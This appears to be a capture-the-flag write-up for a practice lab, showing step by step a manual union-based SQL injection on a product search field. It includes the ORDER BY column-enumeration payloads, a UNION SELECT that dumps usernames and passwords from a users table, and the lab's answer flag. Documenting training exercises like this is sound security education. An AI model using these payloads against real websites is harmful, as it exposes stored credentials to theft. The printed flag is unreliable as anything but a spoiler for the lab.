HackSmarter – Chapter 11.10
Challenge: SQL Injection (Manual)

Target
10.1.24.223

Vulnerability
Union-Based SQL Injection in the "Search Products" functionality.

Objective
Dump usernames and passwords from the backend database and retrieve the admin password (flag).


------------------------------------------------
1. Identify SQL Injection
------------------------------------------------

Test payload:

' ORDER BY 1 --

Page loads normally → query executes → SQL injection confirmed.


------------------------------------------------
2. Determine Number of Columns
------------------------------------------------

Test sequential ORDER BY payloads:

' ORDER BY 1 --
' ORDER BY 2 --
' ORDER BY 3 --
' ORDER BY 4 --
' ORDER BY 5 --
' ORDER BY 6 --

Result:

ORDER BY 1 → works  
ORDER BY 2 → works  
ORDER BY 3 → works  
ORDER BY 4 → works  
ORDER BY 5 → works  
ORDER BY 6 → error  

Error message:

SQL Error: 1st ORDER BY term out of range - should be between 1 and 5

Conclusion:

Number of columns = 5


------------------------------------------------
3. Identify Visible Columns
------------------------------------------------

Test payload:

' UNION SELECT 'AAA','BBB','CCC','DDD','EEE' --

Observed output on page:

BBB
CCC
$DDD

Interpretation:

Column 2 → product title
Column 3 → description
Column 4 → price field


------------------------------------------------
4. Dump Database Credentials
------------------------------------------------

Use visible columns to display database fields.

Payload:

' UNION SELECT NULL,username,password,'0',NULL FROM users --

Result displayed on page:

admin
Flag{SQLi_Is_Fun_And_Dangerous}


------------------------------------------------
5. Final Flag
------------------------------------------------

Flag{SQLi_Is_Fun_And_Dangerous}


------------------------------------------------
Key Concepts Practiced
------------------------------------------------

Union-Based SQL Injection
Column enumeration using ORDER BY
Identifying visible columns
Extracting database data with UNION SELECT
Manual SQL injection exploitation


------------------------------------------------
Pentesting Workflow Applied
------------------------------------------------

Recon
↓
Identify input field
↓
Test SQL syntax break
↓
Enumerate columns
↓
Identify visible output columns
↓
Use UNION SELECT to extract data
↓
Capture flag and document findings
